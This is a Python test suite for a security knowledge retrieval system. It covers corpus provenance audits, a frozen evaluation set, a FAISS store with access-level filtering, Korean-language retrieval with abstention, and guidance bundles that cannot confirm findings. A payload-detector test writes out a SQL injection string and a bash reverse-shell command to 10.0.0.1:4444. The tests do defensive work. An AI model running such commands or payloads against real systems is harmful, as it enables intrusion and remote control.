from __future__ import annotations

from pathlib import Path

import pytest
from pydantic import ValidationError

from vsai.core.skill_loader import SkillLoader
from vsai.core.skill_router import SkillRouter
from vsai.knowledge.arena_bridge import ArenaKnowledgeBridge
from vsai.knowledge.corpus import (
    VerifiedExperienceStore,
    _make_structured_doc,
    audit_corpus_safety_and_provenance,
    build_expanded_official_knowledge_pack,
    load_existing_2819_documents,
    load_full_official_knowledge_corpus,
)
from vsai.knowledge.eval_benchmark import (
    build_frozen_v42_eval_queries,
    compute_eval_set_sha256,
)
from vsai.knowledge.retrievers import (
    BM25OkapiRetriever,
    FaissCpuVectorStore,
    HybridBm25FaissRetriever,
    HybridWithCpuRerankerRetriever,
    LegacyHashedBoWRetriever,
    LightweightCpuReranker,
    MultilingualCpuEmbedding,
    MultilingualDenseInMemoryRetriever,
    MultilingualFaissCpuRetriever,
)
from vsai.knowledge.schemas import KnowledgeGuidanceBundle, detect_executable_payload_hits


def test_v42_corpus_counts_provenance_and_official_vs_experience_separation() -> None:
    """기존 2819건 무수정 로드 + 확장팩 64건 출처·해시·비실행 안전성 + 공식 지식/경험 메모리 분리를 검증한다."""
    ex = load_existing_2819_documents()
    assert len(ex) == 2819
    audit_ex = audit_corpus_safety_and_provenance(ex)
    assert audit_ex["by_category"] == {"cisa_kev": 1815, "curated_skill": 20, "mitre_cwe": 984}
    assert audit_ex["missing_provenance_count"] == 0
    assert audit_ex["official_only_clean"] is True

    full = load_full_official_knowledge_corpus(include_expanded_pack=True)
    assert len(full) == 2819 + len(build_expanded_official_knowledge_pack())
    audit_full = audit_corpus_safety_and_provenance(full)
    assert audit_full["official_only_clean"] is True
    assert audit_full["executable_payload_violations_count"] == 0
    assert audit_full["by_category"].get("nvd_cve", 0) == 4
    for expected_cat in (
        "owasp_top10",
        "owasp_asvs",
        "owasp_cheatsheet",
        "owasp_wstg",
        "vendor_advisory",
        "public_analysis_digest",
    ):
        assert audit_full["by_category"].get(expected_cat, 0) >= 6

    # 실행 가능 공격 페이로드가 포함된 원격/분석 문서 차단 검증
    assert detect_executable_payload_hits("use ' OR 1=1 -- to dump") != []
    assert detect_executable_payload_hits("run bash -i >& /dev/tcp/10.0.0.1/4444") != []
    with pytest.raises(ValueError):
        _make_structured_doc(
            doc_id="bad_exec_doc",
            category="public_analysis_digest",
            canonical_ids=["CWE-89"],
            title="Unsafe PoC",
            summary="Contains executable payload ' OR 1=1 --",
            root_cause="unsafe",
            impact="unsafe",
            normal_alternatives=[],
            defense_requirements=[],
            remediation=[],
            keywords=["sqli"],
            source="untrusted",
            version="1",
            license_name="test",
            trust_level="untrusted_public_analysis",
            is_untrusted_remote=True,
        )


def test_v42_frozen_eval_benchmark_integrity_and_no_cwe_hardcoding() -> None:
    """동결된 평가 세트가 7대 유형·미사용 분할·CWE 번호 미포함 자연어 규칙을 모두 충족해야 한다."""
    queries = build_frozen_v42_eval_queries()
    assert len(queries) == 40
    assert sum(1 for q in queries if q.split == "dev_diag") == 26
    assert sum(1 for q in queries if q.split == "eval_unseen") == 14
    assert sum(1 for q in queries if q.expect_abstention) == 5
    assert sum(1 for q in queries if q.requires_multi_evidence) >= 12
    assert all("cwe-" not in q.query_text.lower() for q in queries)
    assert compute_eval_set_sha256(queries) == compute_eval_set_sha256(build_frozen_v42_eval_queries())


def test_v42_faiss_cpu_store_roundtrip_and_access_prefilter(tmp_path: Path) -> None:
    """FAISS CPU 벡터 저장소가 저장·재로딩 및 access_level 사전 필터링을 정확히 수행해야 한다."""
    emb = MultilingualCpuEmbedding()
    store = FaissCpuVectorStore(dim=emb.dim)
    store.upsert("doc_std", emb.embed("broken access control ownership check"), {"access_level": "standard"})
    store.upsert("doc_res", emb.embed("restricted internal policy audit rule"), {"access_level": "restricted"})

    disk_mb = store.save(tmp_path / "faiss_idx")
    assert disk_mb > 0.0
    reloaded = FaissCpuVectorStore.load(tmp_path / "faiss_idx")

    qvec = emb.embed("restricted internal policy audit rule")
    std_only = reloaded.search(qvec, top_k=5, allowed_access_levels={"standard"})
    assert [did for did, _ in std_only] == ["doc_std"]
    both = reloaded.search(qvec, top_k=5, allowed_access_levels={"standard", "restricted"})
    assert both[0][0] == "doc_res"


def test_v42_retrievers_ko_grounding_abstention_and_experience_layer_isolation() -> None:
    """A~F 교체 가능 검색기, 한국어 질의 정확도, OOD 기권, 공식 지식 vs 경험 메모리 분리를 검증한다."""
    # 확장 공식 지식(64건) + 기존 CISA KEV 교란 문서(40건) + 자체 경험 1건 구성
    ex_docs = load_existing_2819_documents()
    kev_distractors = [d for d in ex_docs if d.category == "cisa_kev"][:40]
    official_subset = build_expanded_official_knowledge_pack() + kev_distractors

    exp_store = VerifiedExperienceStore()
    exp_doc = exp_store.add_verified_experience(
        exp_id="local_exp_1",
        title="Verified Experiment: Team Shared Notice HTTP 200",
        summary="팀 공지 HTTP 200 정상 공유 실험 기록",
        root_cause="정상 팀 공유 정책",
        normal_alternatives=["팀 공지는 정상 공유"],
        defense_requirements=["정상 공지 보존"],
        remediation=["수정 불필요"],
        canonical_ids=["CWE-639"],
        source_run_id="v42_unit_test",
        evidence_refs=["ev:v42_unit:team_notice_200"],
        source_evidence_sha256="b" * 64,
        experience_origin="preauthored_synthetic_fixture",
        verified_by_independent_check=True,
    )
    combined_docs = official_subset + [exp_doc]

    emb = MultilingualCpuEmbedding()
    reranker = LightweightCpuReranker()
    mat = emb.embed_batch([d.to_dense_embedding_text() for d in combined_docs])

    ko_idor = "로그인한 일반 사용자가 주문 번호 파라미터만 바꿔 다른 고객 주문 정보를 조회하는 권한 결함과 수정 방법"
    ko_ood = "오늘 오후 서울 강남구 기온과 미세먼지 농도 및 우산 필요 여부"

    # A~F 전체 실행 및 검증
    retrievers = [
        LegacyHashedBoWRetriever(),
        BM25OkapiRetriever(),
        MultilingualDenseInMemoryRetriever(embedder=emb),
        MultilingualFaissCpuRetriever(embedder=emb),
        HybridBm25FaissRetriever(embedder=emb),
        HybridWithCpuRerankerRetriever(embedder=emb, reranker=reranker),
    ]
    for r in retrievers:
        r.build_index(combined_docs, precomputed_embeddings=mat, precomputed_embed_seconds=0.01)

    # C, D, E, F는 한국어 IDOR 질의에서 접근통제/IDOR 관련 공식 문서를 상위에 반환하고 OOD에서는 기권해야 한다
    idor_expected = {
        "owasp_t10_a01",
        "owasp_asvs_v4_access_control",
        "owasp_cs_authorization",
        "owasp_wstg_athz_04_idor",
        "nvd_cve_api_bola_pattern",
        "pub_digest_idor_multi_tenant",
    }
    for r in retrievers[2:]:
        out_sec = r.search(ko_idor, top_k=5, allow_experience_layer=False)
        assert out_sec.abstained is False, f"{r.name} unexpectedly abstained on KO IDOR query"
        top_ids = [h.doc_id for h in out_sec.hits]
        assert any(did in idor_expected for did in top_ids[:3]), f"{r.name} missed IDOR in top3: {top_ids}"
        # allow_experience_layer=False일 때 자체 실험 경험 문서는 절대 섞이면 안 된다
        assert exp_doc.doc_id not in top_ids
        assert all(h.is_independent_evidence is False for h in out_sec.hits)

        out_ood = r.search(ko_ood, top_k=5, allow_experience_layer=False)
        assert out_ood.abstained is True, f"{r.name} failed to abstain on OOD weather query (score={out_ood.top_raw_score})"
        assert out_ood.hits == []

    # SkillRouter에 Hybrid 어댑터를 인터페이스 변경 없이 플러그인 가능함을 검증
    skills = SkillLoader("vsai/skills").load_all()
    hybrid = retrievers[4]
    router_compat = SkillRouter(skills=skills, retriever=hybrid)
    assert router_compat.retrieve(ko_ood, top_k=2) == []


def test_v42_arena_knowledge_bridge_cannot_confirm_finding_and_structures_guidance() -> None:
    """ArenaKnowledgeBridge는 독립 Evidence와 분리되며, 원인·정상 대안·방어 요구사항·수정 권고를 구조화한다."""
    # 스키마 불변식: is_independent_evidence=True 또는 can_confirm_finding=True 생성 시 ValidationError
    with pytest.raises(ValidationError):
        KnowledgeGuidanceBundle(
            query="test",
            retriever_name="test",
            is_independent_evidence=True,  # type: ignore[arg-type]
        )
    with pytest.raises(ValidationError):
        KnowledgeGuidanceBundle(
            query="test",
            retriever_name="test",
            can_confirm_finding=True,  # type: ignore[arg-type]
        )

    docs = build_expanded_official_knowledge_pack()
    emb = MultilingualCpuEmbedding()
    mat = emb.embed_batch([d.to_indexable_text() for d in docs])
    hybrid = HybridBm25FaissRetriever(embedder=emb)
    hybrid.build_index(docs, precomputed_embeddings=mat, precomputed_embed_seconds=0.01)

    bridge = ArenaKnowledgeBridge(hybrid, {d.doc_id: d for d in docs})
    bundle = bridge.consult_for_hypothesis(
        "같은 팀 공지사항 API가 두 팀원에게 HTTP 200을 반환할 때 정상 공유와 권한 결함을 구분하는 기준",
        top_k=5,
    )
    assert bundle.is_independent_evidence is False
    assert bundle.can_confirm_finding is False
    assert bundle.abstained_no_grounding is False
    assert len(bundle.candidate_root_causes) >= 1
    assert len(bundle.normal_operation_alternatives) >= 1
    assert len(bundle.defense_requirements) >= 1
    assert len(bundle.remediation_guidance) >= 1
    assert len(bundle.provenance_summary) >= 1

    boundary = bridge.summarize_v44_extension_boundary()
    assert boundary["can_confirm_finding_from_rag_alone"] is False
    assert boundary["ppo_status"] == "DEFERRED"
    assert boundary["finetuning_status"] == "DEFERRED"
